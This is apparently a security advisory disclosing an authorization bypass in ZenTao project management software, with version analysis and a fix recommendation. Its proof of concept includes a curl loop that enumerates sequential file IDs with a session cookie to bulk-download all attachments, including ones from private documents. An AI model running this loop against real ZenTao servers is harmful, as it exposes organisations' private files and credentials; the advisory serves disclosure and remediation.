# ZTA-2026-001 — ZenTao PMS Arbitrary Attachment Read via Authorization Bypass

| | |
|---|---|
| **Product** | ZenTao Project Management System (open source) |
| **Vendor** | Easycorp / Qingdao Easysoft Network Technology Co., Ltd. |
| **Affected versions** | 21.7 through 22.7 (regression introduced in 21.7, May 2025; 20.7–21.6 NOT affected) |
| **Component** | `module/file/control.php` → `read()`, `module/file/model.php` → `checkPriv()` |
| **Class** | Missing Authorization (CWE-862), Authorization Bypass Through User-Controlled Key (CWE-639) |
| **CVSS 3.1** | `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` = **6.5 Medium** |
| **CNVD** | CNVD-C-2026-1093908 |

## Summary

The attachment read endpoint `file->read` (`/index.php?m=file&f=read&fileID=N`) is registered in the framework `logonMethods` whitelist, so **any authenticated account — even one with zero privileges — can invoke it**. The authorization function `checkPriv()` unconditionally returns `true` for two attachment classes:

1. Attachments with `extra='editor'` — every image pasted into documents/stories/bugs through the rich-text editor is permanently tagged `editor`. The tag is **never cleared** even after the file becomes attached to a private (`acl=private`) object, so the ACL check of the parent object (`checkPrivDoc` etc.) is never reached.
2. Orphaned attachments with empty `objectType`/`objectID`.

Since `zt_file.id` is a sequential integer, an attacker enumerating `fileID=1,2,3…N` can bulk-download **all attachments site-wide**, including images embedded in private documents — typically architecture diagrams, credential screenshots, contracts, and reproduction evidence.

## Proof of Concept

```
# 1. Admin pastes an image into a private document (acl=private) and publishes it.
#    The file row becomes: objectType=doc objectID=1 extra='editor'

# 2. A low-privilege account accessing the document is properly denied:
GET /index.php?m=doc&f=view&docID=1
→ "无查看权限" (no viewing permission)

# 3. The same account directly reads the attachment — full content returned:
GET /index.php?m=file&f=read&fileID=6
→ HTTP 200, image/png, 27921 bytes (complete file)

# 4. Enumeration loop downloads everything:
for i in $(seq 1 N); do
  curl -b "zentaosid=$TOKEN" "http://TARGET/index.php?m=file&f=read&fileID=$i" -o file_$i
done
```

Verified evidence (screen recordings + step-by-step screenshots + database before/after) was submitted to CNVD with the original report.

## Version Analysis

Git tag comparison shows the `extra='editor'` bypass branch in `checkPriv()` was introduced in **21.7 (2025-05)**. Versions 20.7–21.6 correctly enforce parent-object ACL for editor attachments. This is a **security regression**, not legacy behavior.

## Fix Recommendation

Remove the unconditional bypass branches for `extra='editor'` and empty `objectType`/`objectID` in `checkPriv()`; enforce the parent object's ACL for every attachment read.

## Credit

WhiteSRC — 2026-12-01
